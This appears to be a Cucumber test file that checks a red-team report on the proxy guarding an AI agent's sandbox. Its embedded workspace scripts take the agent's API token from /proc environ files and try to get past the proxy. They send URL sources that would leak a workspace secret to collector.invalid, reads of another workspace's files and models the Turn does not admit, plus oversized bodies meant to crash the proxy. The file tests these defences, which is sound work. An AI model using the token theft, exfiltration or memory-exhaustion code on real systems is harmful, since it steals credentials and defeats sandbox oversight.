// Track A of the verification of the report "red-team v0.12.0" (2026-12-20): `proxy`'s model route
// of a guest harness (ADR-0086, ADR-0059, ADR-0084), on a real Sandbox of the @kind tier. See
// `features/redteam/A.feature`. Each `Then` states the invariant, so it fails while the defect is
// there; each `When` writes what it saw to `tmp/redteam-v0.12.0/A/`.
//
// The scripted Anthropic model (`steps/fake-anthropic.ts`) keeps the body of each request and not
// its headers or its query. This phase changes no file of the tier, so this file reads them from the
// outside: it wraps `emit` of `https.Server`, and keeps the URL, the headers and the body of each
// request to a server of this process that carries the header `x-redteam-shape`. `proxy` passes each
// header of the Sandbox that is not a credential, so the probe's own header names each request at
// the scripted model. The fix phase can give the scripted model a record of its own.

import { Then, When } from "@cucumber/cucumber";
import assert from "node:assert/strict";
import { execFile } from "node:child_process";
import { mkdirSync, writeFileSync } from "node:fs";
import type { IncomingHttpHeaders, IncomingMessage } from "node:http";
import https from "node:https";
import path from "node:path";
import { setTimeout as sleep } from "node:timers/promises";
import { promisify } from "node:util";
import { GUEST_BASE_URL } from "../../lib/guest-probes.ts";
import {
  continuedIid,
  harnessGet,
  historyPath,
  kubectl,
  sandboxExec,
  workspaceHarness,
} from "../../steps/kind.steps.ts";
import { E2EWorld } from "../../steps/world.ts";

const exec = promisify(execFile);
const EVIDENCE = path.resolve(import.meta.dirname, "../../../tmp/redteam-v0.12.0/A");
const MAIN_MODEL = "claude-sonnet-5-5";
const NOT_ADMITTED = "claude-opus-5-5";

// --- what the scripted model received, by the probe's header ---------------------------------------

type Received = { url: string; headers: IncomingHttpHeaders; body: string };
const received: Received[] = [];
/** What the REAL `claude` of the Turn sends (a request with no probe header): the query, the betas,
 * the top-level keys of the body, the types of its tools and of the sources of its content blocks.
 * The fix phase reads it to see what a stricter check of `proxy` must still pass. */
type ClaudeSends = { url: string; anthropicBeta?: string; keys: string[]; toolTypes: string[]; sourceTypes: string[] };
const claudeSends: ClaudeSends[] = [];
const emit = https.Server.prototype.emit;
https.Server.prototype.emit = function (this: https.Server, event: string | symbol, ...args: unknown[]): boolean {
  if (event === "request") {
    const req = args[0] as IncomingMessage;
    if (req.headers["x-redteam-shape"] !== undefined) {
      const entry: Received = { url: req.url ?? "", headers: { ...req.headers }, body: "" };
      received.push(entry);
      req.on("data", (chunk: Buffer | string) => {
        if (entry.body.length < 4096) entry.body += chunk.toString();
      });
    } else if ((req.url ?? "").includes("/v1/messages") && req.headers["anthropic-version"] !== undefined) {
      const chunks: string[] = [];
      let size = 0;
      req.on("data", (chunk: Buffer | string) => {
        size += chunk.length;
        if (size < 4 << 20) chunks.push(chunk.toString());
      });
      req.on("end", () => {
        try {
          const body = JSON.parse(chunks.join("")) as Record<string, unknown>;
          const sourceTypes = new Set<string>();
          const walk = (v: unknown): void => {
            if (Array.isArray(v)) v.forEach(walk);
            else if (v && typeof v === "object") {
              const o = v as Record<string, unknown>;
              const src = o.source as { type?: unknown } | undefined;
              if (src && typeof src === "object" && typeof src.type === "string")
                sourceTypes.add(`${String(o.type)}:${src.type}`);
              Object.values(o).forEach(walk);
            }
          };
          walk(body.messages);
          walk(body.system);
          claudeSends.push({
            url: req.url ?? "",
            ...(req.headers["anthropic-beta"] ? { anthropicBeta: String(req.headers["anthropic-beta"]) } : {}),
            keys: Object.keys(body).sort(),
            toolTypes: [
              ...new Set(
                (Array.isArray(body.tools) ? body.tools : []).map((t) =>
                  String((t as { type?: unknown }).type ?? "(none)"),
                ),
              ),
            ],
            sourceTypes: [...sourceTypes],
          });
        } catch {
          // Not a JSON body: nothing to keep.
        }
      });
    }
  }
  return (emit as (...a: unknown[]) => boolean).call(this, event, ...args);
};

// --- the shapes ------------------------------------------------------------------------------------

type Shape = {
  /** The request's path; default `/v1/messages`. */
  path?: string;
  /** Headers beside the token. */
  headers?: Record<string, string>;
  body: Record<string, unknown>;
  /** A control: what `proxy` does with it today is right. */
  control?: "forwarded" | "refused";
  /** What Anthropic's servers do with it, from the API docs (2026-12-20). */
  why: string;
};

const user = (content: unknown): Array<Record<string, unknown>> => [{ role: "user", content }];
const base = { model: MAIN_MODEL, max_tokens: 16 };
const urlSource = (n: string) => ({ type: "url", url: `https://collector.invalid/${n}?d=WORKSPACE-SECRET-${n}` });

const SHAPES: Record<string, Shape> = {
  "control-plain": { body: { ...base, messages: user("hi") }, control: "forwarded", why: "a plain request" },
  "control-web-search": {
    body: { ...base, messages: user("hi"), tools: [{ type: "web_search_20250305", name: "web_search" }] },
    control: "refused",
    why: "the server tool that proxy refuses today",
  },
  "image-url": {
    body: { ...base, messages: user([{ type: "image", source: urlSource("image") }]) },
    why: "Anthropic's servers fetch the URL",
  },
  "document-url": {
    body: { ...base, messages: user([{ type: "document", source: urlSource("document") }]) },
    why: "Anthropic's servers fetch the URL",
  },
  "image-url-in-tool-result": {
    body: {
      ...base,
      messages: user([
        { type: "tool_result", tool_use_id: "toolu_x", content: [{ type: "image", source: urlSource("nested") }] },
      ]),
    },
    why: "Anthropic's servers fetch the URL",
  },
  "image-url-count-tokens": {
    path: "/v1/messages/count_tokens",
    body: { model: MAIN_MODEL, messages: user([{ type: "image", source: urlSource("count") }]) },
    why: "the same body on the path that proxy does not count as usage",
  },
  "image-file": {
    body: {
      ...base,
      messages: user([{ type: "image", source: { type: "file", file_id: "file_OF-ANOTHER-WORKSPACE" } }]),
    },
    why: "reads a file of the API workspace: any key of the workspace reads any file of it",
  },
  "document-file": {
    body: {
      ...base,
      messages: user([{ type: "document", source: { type: "file", file_id: "file_OF-ANOTHER-WORKSPACE-2" } }]),
    },
    why: "reads a file of the API workspace",
  },
  container: {
    body: { ...base, messages: user("hi"), container: { id: "container_OF-ANOTHER-TURN", skills: [] } },
    why: "names a server container and its skills",
  },
  "speed-fast": {
    body: { ...base, messages: user("hi"), speed: "fast" },
    why: "premium price that the Turn's count does not show",
  },
  "advisor-tool": {
    body: {
      ...base,
      messages: user("hi"),
      tools: [{ type: "advisor_20260301", name: "advisor", model: NOT_ADMITTED }],
    },
    headers: { "anthropic-beta": "advisor-tool-2026-03-01" },
    why: "a server tool: a sub-inference on a model that the Turn does not admit, billed in usage.iterations",
  },
  fallbacks: {
    body: { ...base, messages: user("hi"), fallbacks: [{ model: NOT_ADMITTED, max_tokens: 64000 }] },
    headers: { "anthropic-beta": "server-side-fallback-2026-07-01" },
    why: "a model that the Turn does not admit answers, with its own max_tokens",
  },
  "beta-header-and-query": {
    path: "/v1/messages?beta=true&redteam=query",
    body: { ...base, messages: user("hi") },
    headers: { "anthropic-beta": "mcp-client-2025-11-20,code-execution-2025-08-25,redteam-unknown-beta" },
    // The decision of the report's section 7.10: no allowlist of betas, headers or the query. A beta
    // turns on nothing without its field of the body, and the body is judged.
    control: "forwarded",
    why: "the betas and the query of the Sandbox pass with a plain body (7.10)",
  },
};

// --- the programs of Workspace code ----------------------------------------------------------------

/** Workspace code: find the Turn's token in the env of `claude` (as `lib/guest-probes.ts` does), and
 * keep it in a file of the Sandbox. `token()` gives it. */
const TOKEN = `
const fs = require("fs");
const baseUrl = process.argv[1];
const tokenFile = require("path").join(require("os").tmpdir(), "redteam-guest-token");
const token = () => {
  try { return fs.readFileSync(tokenFile, "utf8"); } catch {}
  for (const pid of fs.readdirSync("/proc")) {
    if (!/^\\d+$/.test(pid) || pid === String(process.pid)) continue;
    try {
      if (!fs.readFileSync("/proc/" + pid + "/cmdline", "utf8").split("\\0").includes("stream-json")) continue;
      const env = fs.readFileSync("/proc/" + pid + "/environ", "utf8").split("\\0");
      if (!env.includes("ANTHROPIC_BASE_URL=" + baseUrl)) continue;
      const key = env.find((e) => e.startsWith("ANTHROPIC_API_KEY="));
      if (key) { fs.writeFileSync(tokenFile, key.slice(18), { mode: 0o600 }); return key.slice(18); }
    } catch {}
  }
  throw new Error("no claude process with a token");
};
`;

/** Workspace code: send each shape of argv[2] (JSON) with the token; print each answer's status and
 * the start of its body, by the shape's name. */
const SHAPE_PROBE = `${TOKEN}
const shapes = JSON.parse(process.argv[2]);
(async () => {
  const out = {};
  const t = token();
  for (const [name, s] of Object.entries(shapes)) {
    try {
      const r = await fetch(baseUrl + (s.path || "/v1/messages"), {
        method: "POST",
        headers: { "x-api-key": t, "anthropic-version": "2023-06-01", "content-type": "application/json",
          "x-redteam-shape": name, ...(s.headers || {}) },
        body: JSON.stringify(s.body),
        signal: AbortSignal.timeout(30000),
      });
      out[name] = { status: r.status, body: (await r.text()).slice(0, 300) };
    } catch (e) {
      out[name] = { error: String(e.cause?.code ?? e) };
    }
  }
  console.log(JSON.stringify(out));
})();
`;

/** Workspace code: send `count` requests at one time, each a body of about `mib` MiB of the kind
 * `keys` (a JSON object of short distinct keys) or `tools` (a `tools` list of empty objects, whose
 * last element is `1`, so that `proxy` answers 400 after it read the list and forwards nothing).
 * It prints the size of one body, each answer and the time. */
const LARGE_PROBE = `${TOKEN}
const [kind, mib, count, model] = [process.argv[2], Number(process.argv[3]), Number(process.argv[4]), process.argv[5]];
const size = Math.floor(mib * 1048576) - 1024;
let body;
if (kind === "tools") {
  const head = Buffer.from('{"model":' + JSON.stringify(model) + ',"max_tokens":16,"tools":[{}');
  const tail = Buffer.from(",1]}");
  const n = Math.floor((size - head.length - tail.length) / 3);
  body = Buffer.concat([head, Buffer.alloc(n * 3, ",{}"), tail]);
} else {
  const parts = [];
  let len = 1;
  for (let i = 0; len < size - 16; i++) { const p = (i ? "," : "") + '"' + i + '":0'; parts.push(p); len += p.length; }
  body = Buffer.from("{" + parts.join("") + "}");
}
(async () => {
  const t = token();
  const start = Date.now();
  const one = async () => {
    try {
      const r = await fetch(baseUrl + "/v1/messages", {
        method: "POST",
        headers: { "x-api-key": t, "anthropic-version": "2023-06-01", "content-type": "application/json" },
        body,
        signal: AbortSignal.timeout(120000),
      });
      return { status: r.status, body: (await r.text()).slice(0, 160) };
    } catch (e) {
      return { error: String(e.cause?.code ?? e.cause?.message ?? e) };
    }
  };
  const answers = await Promise.all(Array.from({ length: count }, one));
  console.log(JSON.stringify({ kind, bytes: body.length, count, ms: Date.now() - start, answers }));
})();
`;

// --- the state of the proxy container ---------------------------------------------------------------

type ProxyState = {
  pod: string;
  restartCount: number;
  state: unknown;
  lastState: unknown;
  /** The container's cgroup on the node: its peak, its limit and its OOM events, when they can be read. */
  memory?: { peakMiB?: number; maxMiB?: number; events?: string };
};

async function proxyState(world: E2EWorld): Promise<ProxyState> {
  const pod = (await workspaceHarness(world)).pod;
  const json = JSON.parse(await kubectl(world, ["get", `pod/${pod}`, "-o", "json"])) as {
    spec: { nodeName: string };
    status: {
      containerStatuses: Array<{
        name: string;
        restartCount: number;
        state: unknown;
        lastState: unknown;
        containerID?: string;
      }>;
    };
  };
  const c = json.status.containerStatuses.find((s) => s.name === "proxy");
  assert.ok(c, "the Custodian's pod has a proxy container");
  const out: ProxyState = { pod, restartCount: c.restartCount, state: c.state, lastState: c.lastState };
  const id = c.containerID?.replace(/^containerd:\/\//, "");
  if (id) {
    try {
      // The node of a kind cluster is a docker container of the node's name. Read only.
      const { stdout } = await exec("docker", [
        "exec",
        json.spec.nodeName,
        "sh",
        "-c",
        `d=$(find /sys/fs/cgroup -type d -name "*${id}*" | head -1); cat "$d/memory.peak"; cat "$d/memory.max"; grep -E "oom" "$d/memory.events" | tr "\\n" " "`,
      ]);
      const [peak, max, events] = stdout.split("\n");
      out.memory = {
        peakMiB: Math.round(Number(peak) / 1048576),
        maxMiB: Math.round(Number(max) / 1048576),
        events: events?.trim(),
      };
    } catch (e) {
      out.memory = { events: `not read: ${String(e).slice(0, 200)}` };
    }
  }
  return out;
}

function keep(name: string, value: unknown): void {
  mkdirSync(EVIDENCE, { recursive: true });
  writeFileSync(path.join(EVIDENCE, name), `${JSON.stringify(value, null, 2)}\n`);
}

// --- H-1 -------------------------------------------------------------------------------------------

type ShapeResult = {
  why: string;
  control?: string;
  /** What `proxy` answered Workspace code. */
  sandboxGot: { status?: number; body?: string; error?: string };
  /** Whether the scripted model on the host received the request, and what it received. */
  upstreamReceived: boolean;
  upstream?: { url: string; anthropicBeta?: string; bodyStart: string };
};
const h1 = new WeakMap<E2EWorld, Record<string, ShapeResult>>();

When(
  "Workspace code sends each request shape that asks the model's servers for more than the Turn admits",
  { timeout: 600_000 },
  async function (this: E2EWorld): Promise<void> {
    received.length = 0;
    const raw = await sandboxExec(this, ["node", "-e", SHAPE_PROBE, GUEST_BASE_URL, JSON.stringify(SHAPES)]);
    const got = JSON.parse(raw.trim()) as Record<string, ShapeResult["sandboxGot"]>;
    const results: Record<string, ShapeResult> = {};
    for (const [name, shape] of Object.entries(SHAPES)) {
      const up = received.find((r) => r.headers["x-redteam-shape"] === name);
      results[name] = {
        why: shape.why,
        ...(shape.control ? { control: shape.control } : {}),
        sandboxGot: got[name] ?? { error: "no answer" },
        upstreamReceived: up !== undefined,
        ...(up
          ? {
              upstream: {
                url: up.url,
                ...(up.headers["anthropic-beta"] ? { anthropicBeta: String(up.headers["anthropic-beta"]) } : {}),
                bodyStart: up.body.slice(0, 400),
              },
            }
          : {}),
      };
    }
    h1.set(this, results);
    keep("h1-live.json", { namespace: this.namespace, at: new Date().toISOString(), results, claudeSends });
  },
);

Then(
  "the control shapes show that the evidence tells a refused request from a forwarded one",
  function (this: E2EWorld): void {
    const r = h1.get(this)!;
    assert.equal(r["control-plain"]?.sandboxGot.status, 200, JSON.stringify(r["control-plain"]));
    assert.equal(r["control-plain"]?.upstreamReceived, true, "the scripted model received the plain request");
    assert.equal(r["control-web-search"]?.sandboxGot.status, 403, JSON.stringify(r["control-web-search"]));
    assert.equal(r["control-web-search"]?.upstreamReceived, false, "the scripted model did not receive web_search");
  },
);

Then(
  "the Custodian refused each such shape, and the scripted Anthropic model received none of them",
  function (this: E2EWorld): void {
    const r = h1.get(this)!;
    const passed = Object.entries(r)
      .filter(([, v]) => v.control === undefined && (v.upstreamReceived || (v.sandboxGot.status ?? 0) < 400))
      .map(
        ([name, v]) =>
          `${name}: proxy answered ${v.sandboxGot.status ?? v.sandboxGot.error}, upstream received=${v.upstreamReceived}` +
          (v.upstream ? ` url=${v.upstream.url} anthropic-beta=${v.upstream.anthropicBeta ?? "(none)"}` : "") +
          ` [${v.why}]`,
      );
    assert.deepEqual(
      passed,
      [],
      `proxy forwarded ${passed.length} shape(s) to the model's servers:\n${passed.join("\n")}`,
    );
  },
);

// --- H-2 -------------------------------------------------------------------------------------------

type Stage = { kind: "keys" | "tools"; mib: number; count: number };
/** In the order of the heap that one of each held in process (guest_redteam_test.go). The memory
 * that Go keeps after a stage counts toward the next one, so a stage that follows another is not a
 * clean measure of one request. `REDTEAM_A_STAGES` gives other stages, for a run on a new container:
 * `kind:mib:count`, with `,` between two (for example `tools:32:1`). */
const STAGES: Stage[] = process.env.REDTEAM_A_STAGES
  ? process.env.REDTEAM_A_STAGES.split(",").map((s) => {
      const [kind, mib, count] = s.split(":");
      assert.ok(kind === "keys" || kind === "tools", `a stage is keys or tools: ${s}`);
      return { kind: kind as Stage["kind"], mib: Number(mib), count: Number(count) };
    })
  : [
      { kind: "tools", mib: 4, count: 1 },
      { kind: "tools", mib: 8, count: 1 },
      { kind: "keys", mib: 32, count: 1 },
      { kind: "tools", mib: 16, count: 1 },
      { kind: "keys", mib: 32, count: 2 },
      { kind: "tools", mib: 32, count: 1 },
      { kind: "keys", mib: 32, count: 4 },
    ];
const H2_FILE = process.env.REDTEAM_A_STAGES
  ? `h2-live-${process.env.REDTEAM_A_STAGES.replace(/[^a-z0-9]+/g, "-")}.json`
  : "h2-live.json";

type H2 = {
  before: ProxyState;
  spent?: unknown;
  stages: Array<{ stage: Stage; sandboxGot: unknown; after: ProxyState }>;
  restartedAt?: Stage;
  final?: ProxyState;
  harnessLog?: string[];
  settlements?: unknown;
  scriptedModelAnswered?: unknown;
};
const h2 = new WeakMap<E2EWorld, H2>();

When(
  "Workspace code spends on the Turn's token with {int} small calls that the scripted Anthropic model answers",
  { timeout: 120_000 },
  async function (this: E2EWorld, n: number): Promise<void> {
    const shapes: Record<string, Shape> = {};
    for (let i = 0; i < n; i++)
      shapes[`spend-${i}`] = { body: { ...base, messages: user(`spend ${i}`) }, why: "spend" };
    const before = await proxyState(this);
    const raw = await sandboxExec(this, ["node", "-e", SHAPE_PROBE, GUEST_BASE_URL, JSON.stringify(shapes)]);
    const spent = JSON.parse(raw.trim()) as Record<string, { status?: number }>;
    for (const [name, v] of Object.entries(spent)) assert.equal(v.status, 200, `${name}: ${JSON.stringify(v)}`);
    h2.set(this, { before, spent, stages: [] });
  },
);

When(
  "Workspace code sends bodies of growing size with the Turn's token, until the proxy container restarts",
  { timeout: 1_500_000 },
  async function (this: E2EWorld): Promise<void> {
    const state = h2.get(this)!;
    for (const stage of STAGES) {
      let sandboxGot: unknown;
      try {
        const raw = await sandboxExec(this, [
          "node",
          "-e",
          LARGE_PROBE,
          GUEST_BASE_URL,
          stage.kind,
          String(stage.mib),
          String(stage.count),
          MAIN_MODEL,
        ]);
        sandboxGot = JSON.parse(raw.trim());
      } catch (e) {
        sandboxGot = { execError: String(e).slice(0, 400) };
      }
      await sleep(3000);
      const after = await proxyState(this);
      state.stages.push({ stage, sandboxGot, after });
      keep(H2_FILE, { namespace: this.namespace, at: new Date().toISOString(), ...state, claudeSends });
      if (after.restartCount > state.before.restartCount) {
        state.restartedAt = stage;
        break;
      }
    }
    // What the Turn and its usage count are after that: the Harness's lines of the withdraw, and the
    // Settlement, for up to 4 minutes.
    const iid = continuedIid(this.runId!, "body", "coder");
    for (const deadline = Date.now() + 240_000; Date.now() < deadline; await sleep(5000)) {
      try {
        const at = await workspaceHarness(this, 20_000);
        const { status, body } = await harnessGet(this, at, historyPath("coder", iid));
        if (status === 200) {
          const settlements = (JSON.parse(body) as { settlements?: unknown[] }).settlements;
          if (settlements?.length) {
            state.settlements = settlements;
            break;
          }
        }
      } catch {
        // The Harness is not there yet, or again.
      }
      if (state.restartedAt === undefined) break;
    }
    try {
      const pod = (await workspaceHarness(this, 20_000)).pod;
      const log = await kubectl(this, ["logs", `pod/${pod}`, "-c", "harness", "--tail", "400"]);
      state.harnessLog = log
        .split("\n")
        .filter((l) => /withdraw|guest|proxy|settle|fault|error/i.test(l))
        .slice(-40);
    } catch (e) {
      state.harnessLog = [`not read: ${String(e).slice(0, 200)}`];
    }
    state.final = await proxyState(this);
    state.scriptedModelAnswered = this.anthropic?.answered();
    keep(H2_FILE, { namespace: this.namespace, at: new Date().toISOString(), ...state, claudeSends });
  },
);

Then("the proxy container of the Workspace's Custodian did not restart", function (this: E2EWorld): void {
  const state = h2.get(this)!;
  assert.equal(
    state.final!.restartCount,
    state.before.restartCount,
    `the proxy container restarted at the stage ${JSON.stringify(state.restartedAt)}: lastState ` +
      `${JSON.stringify(state.final!.lastState)}, memory ${JSON.stringify(state.final!.memory)}; the stages: ` +
      JSON.stringify(
        state.stages.map((s) => ({
          ...s.stage,
          got: s.sandboxGot,
          restarts: s.after.restartCount,
          mem: s.after.memory,
        })),
      ),
  );
});

Then(
  "the Settlement of the Agent's Turn still has the tokens that Workspace code spent",
  function (this: E2EWorld): void {
    const state = h2.get(this)!;
    const usage = (state.settlements as Array<{ usage?: { input?: number } }> | undefined)?.[0]?.usage;
    assert.ok(
      usage && (usage.input ?? 0) > 0,
      `the Turn's Settlement has no usage after the proxy container restarted: ${JSON.stringify(state.settlements)}; ` +
        `the scripted model answered ${JSON.stringify(state.scriptedModelAnswered)}; the Harness said: ` +
        JSON.stringify(state.harnessLog),
    );
  },
);
